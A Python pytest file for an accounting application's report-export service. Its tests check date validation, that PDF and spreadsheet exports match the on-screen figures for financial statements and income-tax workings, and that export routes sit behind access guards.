@pytest.mark.parametrize("param", ["start_date", "end_date", "as_of_date", "as_of"])
@pytest.mark.parametrize("day", ["2026-02-30", "2026-13-45", "2026-00-10", "2027-02-29", "2026-04-31"])
def test_a_day_that_is_not_on_the_calendar_is_a_422_in_words_and_reads_nothing(monkeypatch, param, day):
    """The query pattern admits any four-two-two digits, so `2026-02-30` used to reach the database's date cast and come back as a
    500 (or, for the Day Book, a 400 worded 'try again')."""
    called = []
    monkeypatch.setattr(door.exports, "export_report", lambda *a, **k: called.append(1))
    r = _http(monkeypatch).get("/api/report-exports/day-book", params={"client_id": CLIENT, param: day})
    assert r.status_code == 422 and not called
    assert param in r.json()["detail"] and "not a real date" in r.json()["detail"]


def test_a_leap_day_is_a_day(monkeypatch):
    seen = []

    def stub(*a, **k):
        seen.append(k["params"])
        return ex.ExportedFile(b"%PDF-1.4 stub", "x.pdf", "application/pdf")

    monkeypatch.setattr(door.exports, "export_report", stub)
    r = _http(monkeypatch).get("/api/report-exports/day-book", params={"client_id": CLIENT, "start_date": "2028-02-29"})
    assert r.status_code == 200 and seen[0]["start_date"] == "2028-02-29"


def test_an_unoffered_format_is_a_422_through_the_real_service(monkeypatch):
    r = _http(monkeypatch).get("/api/report-exports/ar-ageing",
                               params={"client_id": CLIENT, "format": "xlsx"})
    assert r.status_code == 422
    assert "pdf only" in r.json()["detail"]


def test_the_router_is_mounted_behind_the_client_guard():
    from main import app
    paths = {r.path for r in app.routes}
    assert "/api/report-exports/{report}" in paths
    src = (API / "main.py").read_text()
    # `_STAFF` is the client guard and the authenticator guard together (POST-B-013).
    assert re.search(r"include_router\(report_exports_router,\s*dependencies=_STAFF\)", src)
    assert re.search(r"^_STAFF = _CLIENT_GUARD \+ _MFA_GUARD$", src, re.M)


# ── POST-B-171: the Profit and Loss and the Balance Sheet ─────────────────────

def test_a_profit_and_loss_pdf_and_sheet_carry_the_screens_figures():
    svc = svc_for(books())
    screen = svc.profit_loss(FIRM, CLIENT, START, END, basis="accrual")
    text = pdf_text(export("profit-loss", "pdf", svc=svc, start_date=START, end_date=END).content)
    assert "Profit and Loss" in text and rupees_paise(abs(screen["net_profit_paise"])) in text
    xlsx = export("profit-loss", "xlsx", svc=svc, start_date=START, end_date=END)
    ws = workbook(xlsx.content)["Profit and Loss"]
    by_label = {row[0].value: row[1].value for row in ws.iter_rows(min_row=2) if row[0].value}
    net_label = "Net profit" if screen["net_profit_paise"] >= 0 else "Net loss"
    assert Decimal(str(by_label[net_label])) == Decimal(screen["net_profit_paise"]) / 100
    assert Decimal(str(by_label["Gross profit"])) == Decimal(screen["gross_profit_paise"]) / 100
    assert xlsx.filename == "profit-and-loss-2026-04-01-to-2027-03-31.xlsx"


def test_a_balance_sheet_pdf_and_sheet_carry_the_screens_totals_and_say_whether_it_balances():
    svc = svc_for(books())
    screen = svc.balance_sheet(FIRM, CLIENT, END, basis="accrual")
    text = pdf_text(export("balance-sheet", "pdf", svc=svc, as_of_date=END).content)
    assert rupees_paise(screen["total_assets_paise"]) in text
    assert ("The balance sheet balances" in text) == bool(screen["is_balanced"])
    ws = workbook(export("balance-sheet", "xlsx", svc=svc, as_of_date=END).content)["Balance Sheet"]
    by_label = {row[0].value: row[1].value for row in ws.iter_rows(min_row=2) if row[0].value}
    assert Decimal(str(by_label["Total assets"])) == Decimal(screen["total_assets_paise"]) / 100
    assert Decimal(str(by_label["Total liabilities and equity"])) == Decimal(screen["total_liabilities_equity_paise"]) / 100


def test_a_statement_whose_section_does_not_add_up_is_not_printed():
    pl = {"start_date": START, "end_date": END, "gross_profit_paise": 100, "net_profit_paise": 100,
          "revenue": {"label": "Revenue", "lines": [{"account_code": "4000", "account_name": "Sales", "amount_paise": 90}],
                      "total_paise": 100},
          "cost_of_sales": {"label": "Cost of Sales", "lines": [], "total_paise": 0},
          "operating_expenses": {"label": "Operating Expenses", "lines": [], "total_paise": 0}}
    with pytest.raises(ExportRefused) as e:
        B.profit_loss_document(pl)
    assert "does not add up" in str(e.value) and "Nothing was printed" in str(e.value)
    bs = {"as_of_date": END, "assets": [{"label": "Current Assets", "lines": [{"account_name": "Bank", "balance_paise": 50}],
                                         "total_paise": 50}],
          "liabilities": [], "equity": [], "total_assets_paise": 60, "total_liabilities_equity_paise": 0, "is_balanced": False}
    with pytest.raises(ExportRefused):
        B.balance_sheet_document(bs)


def test_a_balance_sheet_whose_sides_differ_is_printed_with_that_said():
    bs = {"as_of_date": END, "assets": [{"label": "Current Assets", "lines": [{"account_name": "Bank", "balance_paise": 500}],
                                         "total_paise": 500}],
          "liabilities": [], "equity": [{"label": "Equity", "lines": [{"account_name": "Capital", "balance_paise": 300}],
                                         "total_paise": 300}],
          "total_assets_paise": 500, "total_liabilities_equity_paise": 300, "is_balanced": False}
    doc = B.balance_sheet_document(bs)
    assert any("DOES NOT BALANCE" in n and "Assets exceed" in n for n in doc.notes)


# ── POST-B-171: the trend, and the trial balance's spreadsheet, are the server's ─────────────────────────────────────

def test_a_trend_pdf_and_sheet_carry_the_screens_figures_and_print_a_nought():
    svc = svc_for(books())
    screen = svc.multi_year_trend(FIRM, CLIENT, ["2025-26", "2026-27"])
    revenue = next(s for s in screen["profit_and_loss"] if s["label"] == "Revenue from operations")
    text = pdf_text(export("schedule-iii-trend", "pdf", svc=svc, years=2, to_fy="2026-27").content)
    assert "Multi-year trend" in text and "2025-26 to 2026-27" in text
    assert rupees_paise(revenue["values_paise"][1]) in text
    assert "A management view, not a statutory statement" in text
    out = export("schedule-iii-trend", "xlsx", svc=svc, years=2, to_fy="2026-27")
    assert out.filename == "trend-2025-26-to-2026-27.xlsx"
    ws = workbook(out.content)["Statement of profit and loss"]
    rows = {r[0].value: [c.value for c in r[1:]] for r in ws.iter_rows(min_row=2) if r[0].value}
    assert Decimal(str(rows["Revenue from operations"][1])) == Decimal(revenue["values_paise"][1]) / 100
    # 2025-26 has no revenue: that is a reading of nought and is printed as one, never left blank as if unknown.
    assert rows["Revenue from operations"][0] == 0


def test_a_trend_ratio_is_worded_as_the_screen_words_it_and_an_undefined_one_is_blank():
    doc = B.schedule_iii_trend_document({
        "fys": ["2025-26", "2026-27"], "dropped_fys": [], "unreadable_fys": [], "basis": "A management view.",
        "profit_and_loss": [], "balance_sheet": [], "gaps": [],
        "ratios": [{"clause": "(a)", "label": "Current Ratio", "unit": "times", "values_bps": [18_000, None]},
                   {"clause": "(d)", "label": "Return on Equity Ratio", "unit": "percent", "values_bps": [1250, 960]},
                   {"clause": "(c)", "label": "Debt Service Coverage Ratio", "unit": "times", "values_bps": [None, None],
                    "unavailable_reason": "needs the principal repaid"}]})
    ratios = doc.tables[2].rows
    assert ratios[0].cells == ("(a) Current Ratio", "1.80 times", None)
    assert ratios[1].cells == ("(d) Return on Equity Ratio", "12.50%", "9.60%")
    assert ratios[2].cells == ("(c) Debt Service Coverage Ratio", "Not computed", "Not computed")


def test_a_trend_with_a_year_that_could_not_be_read_is_refused_not_printed_short():
    with pytest.raises(ExportRefused, match="could not be read"):
        B.schedule_iii_trend_document({"fys": ["2026-27"], "unreadable_fys": ["2025-26"], "profit_and_loss": [],
                                       "balance_sheet": [], "ratios": []})


def test_a_trend_names_the_years_it_left_out_and_refuses_a_window_outside_two_to_ten():
    svc = svc_for(books())
    doc = B.schedule_iii_trend_document(svc.multi_year_trend(FIRM, CLIENT, ["2023-24", "2024-25", "2025-26", "2026-27"]))
    assert any(n.startswith("Left out because nothing is recorded in them: 2023-24, 2024-25") for n in doc.notes)
    with pytest.raises(ExportRefused, match="between two and ten"):
        export("schedule-iii-trend", "pdf", svc=svc, years=11, to_fy="2026-27")


def test_the_trend_screen_and_its_file_ask_for_the_same_years():
    from domain.reporting.trend import fy_labels_ending
    assert fy_labels_ending(5, "2026-27") == ["2022-23", "2023-24", "2024-25", "2025-26", "2026-27"]
    src = (API / "routers" / "accounting.py").read_text()
    assert "fy_labels_ending(years, end_fy)" in src, "the trend endpoint must ask for its window the way the file does"


def test_a_trial_balance_sheet_carries_the_screens_totals():
    svc = svc_for(books())
    screen = svc.trial_balance(FIRM, CLIENT, END, basis="accrual", start_date=START)
    wb = workbook(export("trial-balance", "xlsx", svc=svc, as_of_date=END, start_date=START).content)
    values = [c.value for ws in wb.worksheets for row in ws.iter_rows() for c in row if isinstance(c.value, (int, float))]
    assert float(Decimal(screen["total_debit_paise"]) / 100) in values


def test_a_budget_file_carries_the_screens_figures_and_leaves_an_unset_budget_blank():
    from services import budget_service
    svc = svc_for(books())
    db = FakeDB()
    db.budgets = [{"id": "b1", "account_id": "rev", "budget_paise": 100_000_000}]
    screen = budget_service.budget_vs_actuals(svc, FIRM, CLIENT, "2026-27", db=db)
    sales = next(r for r in screen["rows"] if r["account_id"] == "rev")
    text = pdf_text(export("budget-vs-actuals", "pdf", svc=svc, db=db, fy="2026-27").content)
    assert "Budget against actuals" in text and rupees_paise(sales["variance_paise"]) in text
    out = export("budget-vs-actuals", "xlsx", svc=svc, db=db, fy="2026-27")
    assert out.filename == "budget-vs-actuals-2026-27.xlsx"
    ws = workbook(out.content)["Budget"]
    rows = {r[1].value: [c.value for c in r] for r in ws.iter_rows(min_row=2) if r[1].value}
    assert Decimal(str(rows["Sales"][3])) == Decimal(100_000_000) / 100
    assert Decimal(str(rows["Sales"][-1])) == Decimal(sales["variance_paise"]) / 100
    # An account nobody budgeted has neither a budget nor a variance: blank cells, never noughts.
    doc = B.budget_document({"fy": "2026-27", "quarters": [{"label": "Q1"}], "totals": {},
                             "rows": [{"account_code": "5000", "account_name": "Rent", "account_type": "Expense",
                                       "budget_paise": None, "actuals": {"Q1": 0}, "actual_paise": 0, "variance_paise": None}]})
    assert doc.tables[0].rows[0].cells == ("5000", "Rent", "Expense", None, 0, 0, None)


def test_a_schedule_iii_file_carries_the_statements_with_the_comparative_column():
    svc = svc_for(books())
    screen = svc.schedule_iii(FIRM, CLIENT, START, END)
    text = pdf_text(export("schedule-iii", "pdf", svc=svc, start_date=START, end_date=END).content)
    assert "Schedule III financial statements" in text and "Year to 31 Mar 2027" in text and "Year to 31 Mar 2026" in text
    assert rupees_paise(screen["balance_sheet"]["total_assets_paise"]) in text
    ws = workbook(export("schedule-iii", "xlsx", svc=svc, start_date=START, end_date=END).content)["Schedule III"]
    rows = {r[0].value: [c.value for c in r[1:]] for r in ws.iter_rows(min_row=2) if r[0].value}
    assert Decimal(str(rows["Total assets"][0])) == Decimal(screen["balance_sheet"]["total_assets_paise"]) / 100
    assert Decimal(str(rows["Profit after tax"][0])) == Decimal(screen["profit_and_loss"]["profit_after_tax_paise"]) / 100


def test_a_schedule_iii_caption_that_does_not_add_up_is_not_printed_and_a_missing_comparative_is_said():
    section = {"heading": "I. Shareholders' Funds", "lines": [{"label": "Share capital", "paise": 100}], "total_paise": 150}
    d = {"period": {"fy_start": START, "fy_end": END}, "comparatives": {"present": False, "reason": "No preceding year."},
         "balance_sheet": {"equity_and_liabilities": [section], "assets": [], "is_balanced": False},
         "profit_and_loss": {"revenue": [], "expenses": []}}
    with pytest.raises(ExportRefused, match="does not add up"):
        B.schedule_iii_document(d)
    section["total_paise"] = 100
    doc = B.schedule_iii_document({**d, "balance_sheet": {**d["balance_sheet"], "total_assets_paise": 0,
                                                          "total_equity_liabilities_paise": 100}})
    assert "No preceding year." in doc.notes and len(doc.tables[0].columns) == 2
    assert any("DOES NOT BALANCE" in n for n in doc.notes)


def test_no_screen_builds_a_report_workbook_in_the_browser_any_more():
    """The trend, the export page's three statements, budget against actuals and the Schedule III statements are downloaded from
    the server, and so are the two income-tax workings (MSME section 43B(h) and the AIS review); the browser's workbook writer stays
    only for an import template, which is not a report (POST-B-171)."""
    for rel in ("app/clients/[id]/reports/trend/page.tsx", "components/reports/ExportAndShare.tsx",
                "components/accounting/BudgetVsActuals.tsx", "components/accounting/ScheduleIIIStatements.tsx",
                "components/tax/Msme43bh.tsx", "components/tax/AisReview.tsx"):
        src = (WEB / rel).read_text()
        assert "buildWorkbook" not in src and 'import("xlsx")' not in src, f"{rel} still builds a workbook in the browser"


# ── The two income-tax workings, rendered through the same door (POST-B-171) ─────────────────────────────────────────────────

def _msme_working():
    return {"financial_year": "2026-27", "disallowed_paise": 50_000, "allowed_on_payment_paise": 0, "gaps": ["One supplier is unclassified."],
            "caveats": [], "bills": [{"vendor_name": "Small Co", "bill_no": "B-1", "bill_date": "2026-05-01", "limit_days": 15,
                                      "due_by": "2026-05-16", "total_paise": 118_000, "deductible_paise": 100_000,
                                      "paid_in_time_paise": 50_000, "paid_late_paise": 0, "unpaid_paise": 50_000,
                                      "disallowed_paise": 50_000, "reason": "unpaid at the year end"}],
            "msmed_interest": {"amounts": [{"vendor_name": "Small Co", "bill_no": "B-1", "principal_paise": 50_000,
                                            "from_date": "2026-05-17", "to_date": "2027-03-31", "months": 10, "interest_paise": None,
                                            "reason": "the RBI changed the Bank Rate during the period"}], "gaps": []}}


def test_an_msme_working_file_carries_the_working_and_says_what_it_could_not_charge():
    doc = B.msme_43bh_document(_msme_working())
    out = ex.export_built(doc, "pdf", db=FakeDB(), firm_id=FIRM, client_id=CLIENT, generated_on="2026-10-01")
    text = pdf_text(out.content)
    assert "MSME section 43B(h) working" in text and "Small Co" in text and rupees_paise(50_000) in text
    assert "One supplier is unclassified." in text and "first proviso to section 43B does not reach" in text
    interest = doc.tables[1].rows[0].cells
    assert interest[6] is None, "an interest the working could not charge is an empty cell, never a nought"
    sheet = ex.export_built(doc, "xlsx", db=FakeDB(), firm_id=FIRM, client_id=CLIENT, generated_on="2026-10-01")
    assert sheet.filename == "msme-43bh-2026-27.xlsx"
    assert _formula_elements(sheet.content) == []


def test_an_ais_review_file_marks_an_unreviewed_line_in_words_and_leaves_its_books_figure_blank():
    statement = {"records": [
        {"information_label": "Interest from savings", "transaction_type": "SFT-005", "payer": "Bank", "source": "json",
         "amount_paise": 10_000, "tds_deducted_paise": 0, "books_amount_paise": None, "status": "not_reviewed", "note": None},
        {"information_label": "Professional fees", "transaction_type": "TDS-194J", "payer": "Acme", "source": "manual",
         "amount_paise": 100_000, "tds_deducted_paise": 10_000, "books_amount_paise": 90_000, "status": "amount_mismatch",
         "note": "credit note"}], "summary": {"tax_impact_refused": "No tax figure is estimated here."}}
    doc = B.ais_review_document(statement, "2027-28")
    first, second = (r.cells for r in doc.tables[0].rows)
    assert first[6] is None and first[7] is None and first[8] == "Not reviewed"
    assert second[6] == 90_000 and second[7] == 10_000 and second[8] == "Differs" and second[3] == "Added by the firm"
    out = ex.export_built(doc, "xlsx", db=FakeDB(), firm_id=FIRM, client_id=CLIENT, generated_on="2026-10-01")
    assert out.filename == "ais-review-tax-year-2026-27.xlsx" and _formula_elements(out.content) == []
    with pytest.raises(ExportRefused, match="no AIS statement"):
        B.ais_review_document({"records": []}, "2027-28")


def test_the_ais_words_are_the_screens():
    src = (WEB / "components" / "tax" / "AisReview.tsx").read_text()
    for word in B.AIS_STATUS_WORDS.values():
        assert f'"{word}"' in src, f"the screen does not call a status {word!r}"


def test_the_two_working_routes_ask_their_screens_permissions():
    import ast as _ast
    for rel, func, perm in (("routers/income_tax.py", "msme_section_43bh_export", '"income_tax", "compute"'),
                            ("routers/ais.py", "export_statement", '"income_tax", "read"')):
        src = (API / rel).read_text()
        fn = next(n for n in _ast.walk(_ast.parse(src)) if isinstance(n, _ast.FunctionDef) and n.name == func)
        body = _ast.get_source_segment(src, fn)
        assert f"rbac({perm})" in body and "assert_client_access(current_user, client_id)" in body
        assert "export_built(" in body
